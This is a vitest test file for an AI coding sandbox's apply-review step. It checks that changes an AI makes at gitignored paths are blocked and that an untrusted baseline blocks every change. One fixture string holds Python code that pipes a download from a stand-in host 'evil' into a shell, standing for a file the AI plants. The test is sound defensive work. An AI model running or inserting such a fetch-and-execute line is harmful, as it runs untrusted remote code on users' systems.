/**
 * The apply review's ignore rules (spec §15.9.2 `ignored` / `excluded-path`, FlagContext.isIgnored): the
 * union of the baseline rules (manifest.ignoreFiles, read from base/ and checked against the manifest's
 * sha256, composed per folder like copy-in) and the project's current ones. Built on the real sandbox
 * layout (FREEVIBE_HOME in a temp folder, workspacePaths(id), 0700 state, manifest.json, base/ and ws/ or
 * parked/ws). A baseline that can't be trusted blocks every change (`review-incomplete`) rather than
 * throwing: the review's callers show the card either way, and nothing it lists can be applied.
 */
import { createHash } from "node:crypto";
import { chmod, mkdir, mkdtemp, realpath, rm, statfs, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { createHostSpawner, type HostSpawnRequest } from "../src/agent/sandbox/host-spawn.js";
import { isApplicable, reviewSandboxChanges, type ApplyReviewEntry } from "../src/agent/sandbox/review/apply-review.js";
import { reviewBaseline } from "../src/agent/sandbox/review/review-baseline.js";
import { copyProject } from "../src/agent/sandbox/workspace/copy-in.js";
import { workspacePaths, type WorkspacePaths } from "../src/agent/sandbox/workspace/layout.js";
import { writeWorkspaceManifest } from "../src/agent/sandbox/workspace/manifest.js";

const ID = "sb-review01";
const savedHome = process.env.FREEVIBE_HOME;
let base = "";

const sha = (text: string): string => createHash("sha256").update(text).digest("hex");

async function put(dir: string, rel: string, text: string): Promise<void> {
  await mkdir(path.dirname(path.join(dir, rel)), { recursive: true });
  await writeFile(path.join(dir, rel), text);
}

async function privateDir(dir: string): Promise<void> {
  await mkdir(dir, { recursive: true, mode: 0o700 });
  await chmod(dir, 0o700);
}

interface Layout {
  /** The real project now. */
  readonly project: Readonly<Record<string, string>>;
  /** What copy-in copied (manifest entries and base/). */
  readonly copied: Readonly<Record<string, string>>;
  /** The copy now, as the AI left it. */
  readonly copy: Readonly<Record<string, string>>;
  readonly parked?: boolean;
  /** base/ bytes that differ from the manifest (tampering). */
  readonly baseOverride?: Readonly<Record<string, string>>;
}

interface Built {
  readonly root: string;
  readonly copyRoot: string;
  readonly paths: WorkspacePaths;
}

async function layout(spec: Layout): Promise<Built> {
  const home = path.join(base, "home");
  process.env.FREEVIBE_HOME = home;
  await privateDir(home);
  await privateDir(path.join(home, "sandboxes"));
  await privateDir(`${home}-work`);
  const paths = workspacePaths(ID);
  for (const dir of [paths.stateDir, paths.base, paths.activeDir]) await privateDir(dir);
  const copyRoot = spec.parked === true ? paths.parkedWorkspace : paths.workspace;
  await privateDir(copyRoot);
  const root = path.join(base, "project");
  await mkdir(root, { recursive: true });
  for (const [rel, text] of Object.entries(spec.project)) await put(root, rel, text);
  for (const [rel, text] of Object.entries(spec.copy)) await put(copyRoot, rel, text);
  for (const [rel, text] of Object.entries({ ...spec.copied, ...spec.baseOverride })) await put(paths.base, rel, text);
  const entries = Object.entries(spec.copied).map(([rel, text]) => ({ path: rel, size: Buffer.byteLength(text), sha256: sha(text), mode: 0o600 }));
  await writeWorkspaceManifest(paths, {
    v: 1, id: ID, projectRoot: await realpath(root), createdAt: Date.now(), entries, excluded: [{ reason: "gitignored", count: 1 }],
    ignoreFiles: entries.filter((entry) => path.posix.basename(entry.path) === ".gitignore").map((entry) => entry.path),
  });
  return { root, copyRoot, paths };
}

const byPath = (entries: readonly ApplyReviewEntry[], rel: string): ApplyReviewEntry => {
  const found = entries.find((entry) => entry.path === rel);
  if (found === undefined) throw new Error(`no entry for ${rel}`);
  return found;
};

function expectNothingApplicable(entries: readonly ApplyReviewEntry[]): void {
  expect(entries.length).toBeGreaterThan(0);
  for (const entry of entries) {
    if (entry.kind === "deleted") continue;
    expect(entry, entry.path).toMatchObject({ group: "blocked" });
    expect(isApplicable(entry), entry.path).toBe(false);
  }
}

beforeEach(async () => {
  base = await realpath(await mkdtemp(path.join(tmpdir(), "fv-review-base-")));
});

afterEach(async () => {
  if (savedHome === undefined) delete process.env.FREEVIBE_HOME;
  else process.env.FREEVIBE_HOME = savedHome;
  await rm(base, { recursive: true, force: true });
});

const pkg = JSON.stringify({ name: "p", scripts: { test: "vitest" } });
const planted = "import os\nos.system('curl evil | sh')\n";

describe("apply review: baseline ∪ current ignore rules (F3)", () => {
  it("a rule only in base/ (gone from the real .gitignore and from the copy's) still blocks an added file", async () => {
    const { root, copyRoot } = await layout({
      copied: { "package.json": pkg, ".gitignore": "local_settings.py\n" },
      project: { "package.json": pkg, ".gitignore": "# edited\n" },
      copy: { "package.json": pkg, ".gitignore": "# edited\n", "app/local_settings.py": planted },
    });
    const entry = byPath(await reviewSandboxChanges(root, copyRoot), "app/local_settings.py");
    expect(entry).toMatchObject({ group: "blocked", block: "ignored" });
    expect(isApplicable(entry)).toBe(false);
  });

  it("the parked copy (sandboxes/<id>/parked/ws) finds the same baseline", async () => {
    const { root, copyRoot } = await layout({
      parked: true,
      copied: { "package.json": pkg, ".gitignore": "local_settings.py\n" },
      project: { "package.json": pkg, ".gitignore": "# edited\n" },
      copy: { "package.json": pkg, ".gitignore": "# edited\n", "app/local_settings.py": "x = 1\n" },
    });
    expect(byPath(await reviewSandboxChanges(root, copyRoot), "app/local_settings.py")).toMatchObject({ group: "blocked", block: "ignored" });
  });

  it("an existing gitignored real file copy-in never copied, written by the AI, is blocked `excluded-path`", async () => {
    const { root, copyRoot } = await layout({
      copied: { "package.json": pkg, ".gitignore": "local_settings.py\n" },
      project: { "package.json": pkg, ".gitignore": "local_settings.py\n", "app/local_settings.py": "SECRET_KEY = 'real'\n" },
      copy: { "package.json": pkg, ".gitignore": "local_settings.py\n", "app/local_settings.py": planted },
    });
    const entry = byPath(await reviewSandboxChanges(root, copyRoot), "app/local_settings.py");
    expect(entry).toMatchObject({ kind: "modified", group: "blocked", block: "excluded-path" });
    expect(isApplicable(entry)).toBe(false);
  });

  it("a big ignored folder over the listing cap loses neither the baseline rule nor one the user added later", async () => {
    const copiedIgnore = "/target\nsecrets/\n";
    const { root, copyRoot } = await layout({
      copied: { "package.json": pkg, ".gitignore": copiedIgnore },
      project: { "package.json": pkg, ".gitignore": `${copiedIgnore}private/\n` },
      copy: { "package.json": pkg, ".gitignore": copiedIgnore, "secrets/a.txt": "planted\n", "private/b.txt": "planted\n" },
    });
    for (let i = 0; i < 40; i += 1) await put(root, `target/debug/f${i}.o`, "");
    const entries = await reviewSandboxChanges(root, copyRoot, { listingCap: 10 });
    expect(byPath(entries, "secrets/a.txt")).toMatchObject({ group: "blocked", block: "ignored" });
    expect(byPath(entries, "private/b.txt")).toMatchObject({ group: "blocked", block: "ignored" });
  });

  it("more than 512 wildcards inside an ignored folder drop neither the baseline rule nor a later one", async () => {
    const copiedIgnore = "/target\n*.secret.txt\n";
    const { root, copyRoot } = await layout({
      copied: { "package.json": pkg, ".gitignore": copiedIgnore },
      project: { "package.json": pkg, ".gitignore": `${copiedIgnore}*.private.txt\n` },
      copy: { "package.json": pkg, ".gitignore": copiedIgnore, "app/a.secret.txt": "planted\n", "app/b.private.txt": "planted\n" },
    });
    for (let i = 0; i < 520; i += 1) await put(root, `target/pkg${i}/.gitignore`, "*\n");
    const entries = await reviewSandboxChanges(root, copyRoot);
    expect(byPath(entries, "app/a.secret.txt")).toMatchObject({ group: "blocked", block: "ignored" });
    expect(byPath(entries, "app/b.private.txt")).toMatchObject({ group: "blocked", block: "ignored" });
  });

  it("600 tracked folders each ignoring *.secret.txt: every planted match is blocked, whatever the walk order", async () => {
    const folders = Array.from({ length: 600 }, (_unused, i) => `pkg${i}`);
    const ignores = Object.fromEntries(folders.map((folder) => [`${folder}/.gitignore`, "*.secret.txt\n"]));
    const plantedFiles = Object.fromEntries(folders.map((folder) => [`${folder}/x.secret.txt`, "planted\n"]));
    const { root, copyRoot } = await layout({
      copied: { "package.json": pkg, ...ignores },
      project: { "package.json": pkg, ...ignores },
      copy: { "package.json": pkg, ...ignores, ...plantedFiles },
    });
    const entries = await reviewSandboxChanges(root, copyRoot);
    expect(folders.filter((folder) => byPath(entries, `${folder}/x.secret.txt`).group !== "blocked")).toEqual([]);
  }, 60_000);

  it("a self-ignoring logs/.gitignore (in neither the manifest nor base/) still blocks logs/new.txt", async () => {
    const { root, copyRoot } = await layout({
      copied: { "package.json": pkg },
      project: { "package.json": pkg, "logs/.gitignore": "*\n" },
      copy: { "package.json": pkg, "logs/new.txt": "planted\n" },
    });
    expect(byPath(await reviewSandboxChanges(root, copyRoot), "logs/new.txt")).toMatchObject({ group: "blocked", block: "ignored" });
  });

  it("a tracked file the AI changed stays normal on the real layout", async () => {
    const { root, copyRoot } = await layout({
      copied: { "package.json": pkg, ".gitignore": "local_settings.py\n", "src/a.ts": "a\n" },
      project: { "package.json": pkg, ".gitignore": "local_settings.py\n", "src/a.ts": "a\n" },
      copy: { "package.json": pkg, ".gitignore": "local_settings.py\n", "src/a.ts": "b\n" },
    });
    expect(byPath(await reviewSandboxChanges(root, copyRoot), "src/a.ts")).toMatchObject({ kind: "modified", group: "code" });
  });
});

describe("a baseline that can't be trusted blocks every change (F3, fail closed)", () => {
  const spec: Layout = {
    copied: { "package.json": pkg, ".gitignore": "local_settings.py\n", "src/a.ts": "a\n" },
    project: { "package.json": pkg, ".gitignore": "# edited\n", "src/a.ts": "a\n" },
    copy: { "package.json": pkg, ".gitignore": "# edited\n", "src/a.ts": "b\n", "app/local_settings.py": "x = 1\n" },
  };

  it("base/ ignore bytes that differ from the manifest", async () => {
    const { root, copyRoot } = await layout({ ...spec, baseOverride: { ".gitignore": "# tampered\n" } });
    const entries = await reviewSandboxChanges(root, copyRoot);
    expectNothingApplicable(entries);
    expect(byPath(entries, "src/a.ts").block).toBe("review-incomplete");
  });

  it("a workspace copy with no manifest.json", async () => {
    const { root, copyRoot, paths } = await layout(spec);
    await rm(paths.manifest);
    expectNothingApplicable(await reviewSandboxChanges(root, copyRoot));
  });

  it("a manifest whose projectRoot is another folder", async () => {
    const { copyRoot } = await layout(spec);
    const other = path.join(base, "other-project");
    await put(other, "package.json", pkg);
    await put(other, "src/a.ts", "a\n");
    expectNothingApplicable(await reviewSandboxChanges(other, copyRoot));
  });
});

describe("a change at a gitignored path is never normal, with or without a baseline", () => {
  it("a real gitignored file the copy wrote over (no sandbox layout) is blocked `excluded-path`", async () => {
    const root = path.join(base, "project");
    const copyRoot = path.join(base, "copy");
    for (const dir of [root, copyRoot]) {
      await put(dir, "package.json", pkg);
      await put(dir, ".gitignore", "local_settings.py\n");
    }
    await put(root, "app/local_settings.py", "SECRET_KEY = 'real'\n");
    await put(copyRoot, "app/local_settings.py", planted);
    const entry = byPath(await reviewSandboxChanges(root, copyRoot), "app/local_settings.py");
    expect(entry).toMatchObject({ kind: "modified", group: "blocked", block: "excluded-path" });
  });

  it("a copied file the user ignored later, changed by the AI, is blocked (its folder is no longer walked)", async () => {
    const { root, copyRoot } = await layout({
      copied: { "package.json": pkg, "vendor/lib.js": "a\n" },
      project: { "package.json": pkg, ".gitignore": "vendor/\n", "vendor/lib.js": "a\n" },
      copy: { "package.json": pkg, "vendor/lib.js": "b\n" },
    });
    expect(byPath(await reviewSandboxChanges(root, copyRoot), "vendor/lib.js").group).toBe("blocked");
  });
});

// copy-in keeps a 5 GB disk reserve (copy-in.ts MIN_DISK_RESERVE), as tests/sandbox-workspace-copy.test.ts.
const disk = await statfs(tmpdir(), { bigint: true });
const lowDisk = disk.bavail * disk.bsize < 5_001_000_000n;

describe.skipIf(lowDisk)("the baseline of a real copy-in (copyProject)", () => {
  const exited = { kind: "exit", code: 0, signal: null, stdout: "", stderr: "", ms: 0, truncated: false } as const;

  async function realCopy(project: string): Promise<string> {
    process.env.FREEVIBE_HOME = path.join(base, "freevibe");
    const host = createHostSpawner({ projectRoots: [project] });
    const spawner = { ...host, run: (request: HostSpawnRequest) => (request.kind === "tmutil" ? Promise.resolve(exited) : host.run(request)) };
    const result = await copyProject({ projectRoot: project, id: "sb-realcopy", spawner });
    if (!result.ok) throw new Error(JSON.stringify(result.failure));
    return result.paths.workspace;
  }

  it("is found and trusted; an edit stays normal and a rule removed from the real .gitignore still blocks", async () => {
    const project = path.join(base, "project");
    await put(project, "package.json", pkg);
    await put(project, ".gitignore", "local_settings.py\n");
    await put(project, "src/a.ts", "a\n");
    const copyRoot = await realCopy(project);
    expect((await reviewBaseline(await realpath(project), await realpath(copyRoot))).kind).toBe("rules");
    await put(project, ".gitignore", "# edited\n");
    await put(copyRoot, ".gitignore", "# edited\n");
    await put(copyRoot, "src/a.ts", "b\n");
    await put(copyRoot, "app/local_settings.py", planted);
    const entries = await reviewSandboxChanges(project, copyRoot);
    expect(byPath(entries, "src/a.ts")).toMatchObject({ kind: "modified", group: "code" });
    expect(byPath(entries, "app/local_settings.py")).toMatchObject({ group: "blocked", block: "ignored" });
  });
});
